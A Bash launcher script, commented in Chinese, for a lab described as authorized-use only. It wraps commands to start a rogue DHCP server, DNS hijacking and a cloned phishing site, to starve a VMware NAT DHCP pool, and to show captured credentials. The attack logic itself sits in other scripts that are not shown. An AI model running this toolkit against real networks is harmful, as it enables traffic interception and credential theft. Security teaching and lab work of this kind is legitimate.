#!/usr/bin/env bash
#
# DHCP + DNS MITM 实验统一入口（授权环境使用）
#
#   ./lab.sh init                 生成 lab.conf
#   ./lab.sh doctor               环境/端口/目标检查
#   sudo ./lab.sh setup           启动伪造 DHCP + DNS + 钓鱼 Web
#   sudo ./lab.sh starve          耗尽 VMware NAT DHCP 池（抢答失败时用）
#   ./lab.sh status               查看租约、DNS 查询、捕获凭据
#   ./lab.sh selftest             非 root 自检（Web + 隔离 DHCP）
#   sudo ./lab.sh teardown        停止服务并恢复网络
#   ./lab.sh report               显示实验报告路径
#
set -euo pipefail

LAB_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
CONF="${LAB_CONF:-$LAB_DIR/lab.conf}"

usage() {
  cat <<'EOF'
DHCP + DNS MITM 实验统一入口（授权环境使用）

  ./lab.sh start [--gui-only]   一键启动服务 + Web 图形控制台
  ./lab.sh stop                 停止 Web 控制台和服务
  ./lab.sh init                 生成 lab.conf
  ./lab.sh doctor               环境/端口/目标检查
  ./lab.sh setup --dry-run      只生成配置并检查（不需要 root）
  sudo ./lab.sh setup           启动伪造 DHCP + DNS + 钓鱼 Web
  sudo ./lab.sh starve          耗尽 VMware NAT DHCP 池（抢答失败时用）
  ./lab.sh status               查看租约、DNS 查询、捕获凭据
  ./lab.sh selftest             非 root 自检（Web + DNS + DHCP）
  sudo ./lab.sh teardown        停止服务并恢复网络
  ./lab.sh report               显示实验报告路径
EOF
}

load_conf() {
  if [[ -f "$CONF" ]]; then
    # shellcheck disable=SC1090
    source "$CONF"
  fi
}

require_root() {
  if [[ $EUID -ne 0 ]]; then
    echo "需要 root 权限，请使用: sudo $0 $*" >&2
    exit 1
  fi
}

default_iface() {
  ip route show default 2>/dev/null | awk '{print $5; exit}'
}

cmd_init() {
  if [[ -f "$CONF" ]]; then
    echo "[i] $CONF 已存在，未覆盖。"
  else
    cp "$LAB_DIR/lab.conf.example" "$CONF"
    echo "[+] 已生成 $CONF"
    echo "    请按自己的环境修改 TARGET_MAC / TARGET_IP / PHISH_DOMAIN 后执行:"
    echo "    ./lab.sh doctor && sudo ./lab.sh setup"
  fi
}

cmd_doctor() {
  load_conf
  local iface="${IFACE:-$(default_iface)}"
  local cidr=""
  if [[ -n "$iface" ]]; then
    cidr="$(ip -4 -o addr show dev "$iface" 2>/dev/null | awk '{print $4}' | head -n1 || true)"
  fi

  echo "================ 环境检查 ================"
  echo "[系统] $(uname -srm)"
  echo "[用户] $(id -un) (uid=$(id -u))"
  echo "[接口] ${iface:-未检测到默认路由网卡}"
  [[ -n "$cidr" ]] && echo "[地址] $cidr"
  echo "[路由]"
  ip route show default 2>/dev/null || echo "  无默认路由"
  echo

  echo "[工具]"
  local missing=0
  for c in dnsmasq python3 openssl iptables ss curl dig; do
    if command -v "$c" >/dev/null 2>&1; then
      printf '  %-10s %s\n' "$c" "$(command -v "$c")"
    else
      printf '  %-10s MISSING\n' "$c"
      missing=1
    fi
  done
  if python3 -c 'import scapy' >/dev/null 2>&1; then
    echo "  scapy      $(python3 -c 'import scapy; print(scapy.__version__)')"
  else
    echo "  scapy      MISSING (DHCP 池耗尽/自检需要)"
    missing=1
  fi
  if python3 -c 'import requests, bs4' >/dev/null 2>&1; then
    echo "  clone deps requests/bs4 OK"
  else
    echo "  clone deps MISSING (站点克隆需要: python3-requests python3-bs4)"
    missing=1
  fi
  echo

  echo "[端口 53/67/80/443]"
  if ss -tuln 2>/dev/null | grep -qE ':(53|67|80|443)[[:space:]]'; then
    ss -tulnp 2>/dev/null | grep -E ':(53|67|80|443)[[:space:]]' || true
  else
    echo "  空闲"
  fi
  echo

  echo "[目标]"
  if [[ -n "${TARGET_MAC:-}" ]]; then
    if ip neigh show 2>/dev/null | grep -qi "$TARGET_MAC"; then
      ip neigh show | grep -i "$TARGET_MAC" || true
    else
      echo "  ARP 表中未找到 $TARGET_MAC（目标可能离线或尚未通信）"
    fi
  else
    echo "  未配置 TARGET_MAC"
  fi
  if [[ -n "${TARGET_IP:-}" ]]; then
    if ping -c 1 -W 1 "$TARGET_IP" >/dev/null 2>&1; then
      echo "  $TARGET_IP ping 可达"
    else
      echo "  $TARGET_IP ping 不可达（Windows 防火墙常屏蔽 ICMP，不一定异常）"
    fi
    ip neigh show "$TARGET_IP" 2>/dev/null || true
  fi
  echo

  echo "[本次配置]"
  echo "  IFACE=${iface:-?}"
  echo "  TARGET_MAC=${TARGET_MAC:-?}"
  echo "  TARGET_IP=${TARGET_IP:-?}"
  echo "  DHCP_GATEWAY=${DHCP_GATEWAY:-<Kali IP>}"
  echo "  POOL=${POOL_START:-?}-${POOL_END:-?}"
  echo "  PHISH_DOMAIN=${PHISH_DOMAIN:-?}"
  echo "  EXTRA_SPOOF_DOMAINS=${EXTRA_SPOOF_DOMAINS:-?}"
  echo

  if [[ $missing -eq 1 ]]; then
    echo "[i] 缺少依赖，可执行: sudo apt install dnsmasq python3-scapy python3-requests python3-bs4 openssl iptables curl dnsutils"
  fi
  echo "[下一步] ./lab.sh selftest && sudo ./lab.sh setup"
  echo "=========================================="
}

cmd_setup() {
  load_conf
  local dry=0
  while [[ $# -gt 0 ]]; do
    case "$1" in
      --iface) IFACE="$2"; shift 2 ;;
      --target-mac) TARGET_MAC="$2"; shift 2 ;;
      --target-ip) TARGET_IP="$2"; shift 2 ;;
      --gateway) DHCP_GATEWAY="$2"; shift 2 ;;
      --pool-start) POOL_START="$2"; shift 2 ;;
      --pool-end) POOL_END="$2"; shift 2 ;;
      --domain) PHISH_DOMAIN="$2"; shift 2 ;;
      --extra-domains) EXTRA_SPOOF_DOMAINS="$2"; shift 2 ;;
      --dry-run) dry=1; shift ;;
      -h|--help) usage; exit 0 ;;
      *) echo "未知参数: $1" >&2; usage; exit 1 ;;
    esac
  done
  export IFACE TARGET_MAC TARGET_IP POOL_START POOL_END PHISH_DOMAIN
  export EXTRA_SPOOF_DOMAINS DHCP_GATEWAY
  export UPSTREAM_DNS_1 UPSTREAM_DNS_2 KALI_USER KALI_IP 2>/dev/null || true
  if [[ $dry -eq 1 ]]; then
    exec "$LAB_DIR/setup.sh" --dry-run
  fi
  if [[ $EUID -ne 0 ]]; then
    echo "需要 root 权限，请使用: sudo $0 setup" >&2
    exit 1
  fi
  exec "$LAB_DIR/setup.sh"
}

cmd_starve() {
  require_root "$@"
  load_conf
  export IFACE
  exec "$LAB_DIR/starve.sh" "$@"
}

cmd_status() {
  exec "$LAB_DIR/status.sh"
}

cmd_teardown() {
  require_root "$@"
  load_conf
  export IFACE
  exec "$LAB_DIR/teardown.sh"
}

cmd_selftest() {
  local rc=0
  echo "================ Web/凭据自检 ================"
  if "$LAB_DIR/tests/selftest_web.sh"; then
    echo "[PASS] 钓鱼 Web 与凭据捕获"
  else
    echo "[FAIL] 钓鱼 Web 自检失败"
    rc=1
  fi
  echo
  echo "================ DNS 劫持自检 ================"
  if "$LAB_DIR/tests/selftest_dns.sh"; then
    echo "[PASS] DNS 劫持与 AAAA/CNAME 处理"
  else
    echo "[FAIL] DNS 自检失败"
    rc=1
  fi
  echo
  echo "================ DHCP 隔离自检 ================"
  if "$LAB_DIR/tests/selftest_dhcp.sh"; then
    echo "[PASS] DHCP MAC 过滤与 DORA"
  else
    echo "[FAIL] DHCP 自检失败（若因内核禁止 unshare 导致，可忽略，不影响真实网段使用）"
    rc=1
  fi
  return $rc
}

cmd_report() {
  echo "实验报告: $LAB_DIR/实验报告.md"
  echo "快速说明: $LAB_DIR/README.md"
}

main() {
  local cmd="${1:-help}"
  [[ $# -gt 0 ]] && shift || true
  case "$cmd" in
    start) exec "$LAB_DIR/start.sh" "$@" ;;
    stop) exec "$LAB_DIR/stop.sh" "$@" ;;
    init) cmd_init ;;
    doctor) cmd_doctor ;;
    setup) cmd_setup "$@" ;;
    starve) cmd_starve "$@" ;;
    status) cmd_status ;;
    teardown) cmd_teardown ;;
    selftest) cmd_selftest ;;
    report) cmd_report ;;
    help|-h|--help) usage ;;
    *)
      echo "未知命令: $cmd" >&2
      usage
      exit 1
      ;;
  esac
}

main "$@"
